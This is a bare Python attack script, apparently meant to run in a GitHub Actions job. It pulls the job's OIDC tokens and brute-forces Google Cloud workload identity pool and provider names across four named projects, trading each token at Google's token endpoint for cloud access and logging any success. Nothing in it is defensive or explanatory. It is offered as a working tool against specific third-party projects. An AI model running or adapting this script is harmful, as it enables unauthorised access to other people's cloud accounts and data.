import os, json, urllib.request, urllib.parse, urllib.error, concurrent.futures, time

tok_url = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_URL', '')
tok_tok = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_TOKEN', '')
if not tok_url or not tok_tok:
    print('NO_OIDC_ENV')
    raise SystemExit(0)

def get_tok(aud):
    url = tok_url
    if aud:
        url = url + '&audience=' + urllib.parse.quote(aud, safe='')
    req = urllib.request.Request(url, headers={'Authorization': 'Bearer ' + tok_tok})
    with urllib.request.urlopen(req, timeout=20) as r:
        return json.loads(r.read().decode())['value']

auds = ['', 'https://github.com', 'https://github.com/dondominio']
tokens = {}
for a in auds:
    try:
        tokens[a] = get_tok(a)
    except Exception as e:
        print('TOKERR', a, repr(e)[:200])

projects = ['1024039948738', '798230489180', 'cafe-central-c1cfa', 'ygib-tm']
pools = ['github', 'github-actions', 'github-oidc', 'gh', 'gh-actions', 'oidc', 'default', 'prod', 'production', 'deploy', 'wif', 'workload-identity', 'dondominio', 'web', 'firebase', 'cafe-central', 'ygib-tm']
providers = ['github', 'github-actions', 'github-oidc', 'gh', 'oidc', 'default', 'prod', 'production', 'dondominio', 'firebase', 'gcp']

def attempt(args):
    proj, pool, prov, aud = args
    resource = '//iam.googleapis.com/projects/%s/locations/global/workloadIdentityPools/%s/providers/%s' % (proj, pool, prov)
    body = urllib.parse.urlencode({
        'grant_type': 'urn:ietf:params:oauth:grant-type:token-exchange',
        'audience': resource,
        'scope': 'https://www.googleapis.com/auth/cloud-platform',
        'requested_token_type': 'urn:ietf:params:oauth:token-type:access_token',
        'subject_token_type': 'urn:ietf:params:oauth:token-type:jwt',
        'subject_token': tokens[aud],
    }).encode()
    req = urllib.request.Request('https://sts.googleapis.com/v1/token', data=body, headers={'Content-Type': 'application/x-www-form-urlencoded'})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            txt = r.read().decode(errors='replace')
            return (proj, pool, prov, aud, r.status, txt[:500])
    except urllib.error.HTTPError as e:
        txt = e.read().decode(errors='replace')
        return (proj, pool, prov, aud, e.code, txt[:500])
    except Exception as e:
        return (proj, pool, prov, aud, 'ERR', repr(e)[:200])

jobs = []
for p in projects:
    for pl in pools:
        for pr in providers:
            for a in auds:
                jobs.append((p, pl, pr, a))

results = []
with concurrent.futures.ThreadPoolExecutor(max_workers=16) as ex:
    for res in ex.map(attempt, jobs):
        results.append(res)

with open('out/wif_results.tsv', 'w') as f:
    for r in results:
        f.write('\t'.join(str(x) for x in r) + '\n')

interesting = []
for r in results:
    body = r[5]
    if 'invalid_target' not in body and 'Invalid value for "audience"' not in body:
        interesting.append(r)
    elif '"access_token"' in body:
        interesting.append(r)
with open('out/wif_interesting.txt', 'w') as f:
    for r in interesting:
        f.write('\t'.join(str(x) for x in r) + '\n')
print('TOTAL', len(results), 'INTERESTING', len(interesting))
for r in interesting[:50]:
    print('\t'.join(str(x) for x in r))
